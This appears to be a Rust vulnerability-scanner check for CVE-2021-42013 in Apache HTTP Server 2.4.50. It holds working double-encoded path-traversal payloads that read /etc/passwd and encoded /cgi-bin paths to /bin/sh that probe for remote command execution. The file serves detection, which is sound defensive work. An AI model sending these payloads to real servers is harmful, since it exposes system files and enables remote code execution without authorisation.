use crate::checks::{probe_paths, probe_shell, Check, Meta, RunContext};
use crate::verdict::{CheckResult, Verdict};

pub struct ApacheDouble;

static META: Meta = Meta {
    id: "cve-2021-42013",
    cve: "CVE-2021-42013",
    title: "Apache HTTP Server 2.4.50 double encoding traversal",
    description: "Sends double-encoded traversal probes (....// and ..%252f) under /cgi-bin and /icons and looks for the passwd marker, then sends a benign shell verification probe and looks for command output.",
};

fn paths() -> Vec<String> {
    vec![
        "/cgi-bin/....//....//....//....//etc/passwd".to_string(),
        "/icons/....//....//etc/passwd".to_string(),
        "/cgi-bin/..%252f..%252f..%252fetc/passwd".to_string(),
    ]
}

impl Check for ApacheDouble {
    fn id(&self) -> &'static str {
        META.id
    }

    fn cve(&self) -> &'static str {
        META.cve
    }

    fn title(&self) -> &'static str {
        META.title
    }

    fn description(&self) -> &'static str {
        META.description
    }

    fn run(&self, ctx: &RunContext) -> CheckResult {
        let result = probe_paths(ctx, &META, &paths(), &["root:x:0:"]);
        if result.verdict == Verdict::Vulnerable {
            return result;
        }
        if let Some(found) = probe_shell(
            ctx,
            &META,
            &[
                "/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh",
                "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
            ],
        ) {
            return found;
        }
        result
    }
}
